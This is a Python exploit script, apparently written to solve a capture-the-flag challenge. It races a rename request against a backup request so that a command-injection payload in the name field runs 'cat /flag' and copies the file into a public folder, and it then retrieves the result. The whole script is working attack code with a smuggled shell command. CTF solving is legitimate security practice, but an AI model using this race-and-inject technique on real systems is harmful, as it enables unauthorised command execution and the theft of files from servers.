import argparse
import threading
import time
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode
from urllib.request import Request, urlopen


def post_form(base_url, path, data):
    body = urlencode(data).encode()
    req = Request(
        f"{base_url}{path}",
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    with urlopen(req, timeout=3) as res:
        res.read()


def get_text(base_url, path):
    with urlopen(f"{base_url}{path}", timeout=3) as res:
        return res.status, res.read().decode("utf-8", errors="replace")


def rename(base_url, name):
    post_form(base_url, "/rename", {"name": name})


def backup(base_url):
    try:
        post_form(base_url, "/backup", {})
    except (HTTPError, URLError, TimeoutError):
        pass


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("url", help="Challenge URL, for example http://127.0.0.1:36370")
    parser.add_argument("--tries", type=int, default=80)
    parser.add_argument("--output", default="loot.txt")
    args = parser.parse_args()

    base_url = args.url.rstrip("/")
    payload = f"release;cat /flag > /srv/app/public/{args.output};#"

    for i in range(args.tries):
        rename(base_url, "release")

        t = threading.Thread(target=backup, args=(base_url,))
        t.start()
        time.sleep(0.04)
        rename(base_url, payload)
        t.join()

        try:
            status, text = get_text(base_url, f"/public/{args.output}")
        except HTTPError as exc:
            status, text = exc.code, ""
        except (URLError, TimeoutError):
            status, text = 0, ""

        if status == 200 and text.strip():
            print(text.strip())
            return

        print(f"try {i + 1}: race missed")

    raise SystemExit("exploit failed")


if __name__ == "__main__":
    main()
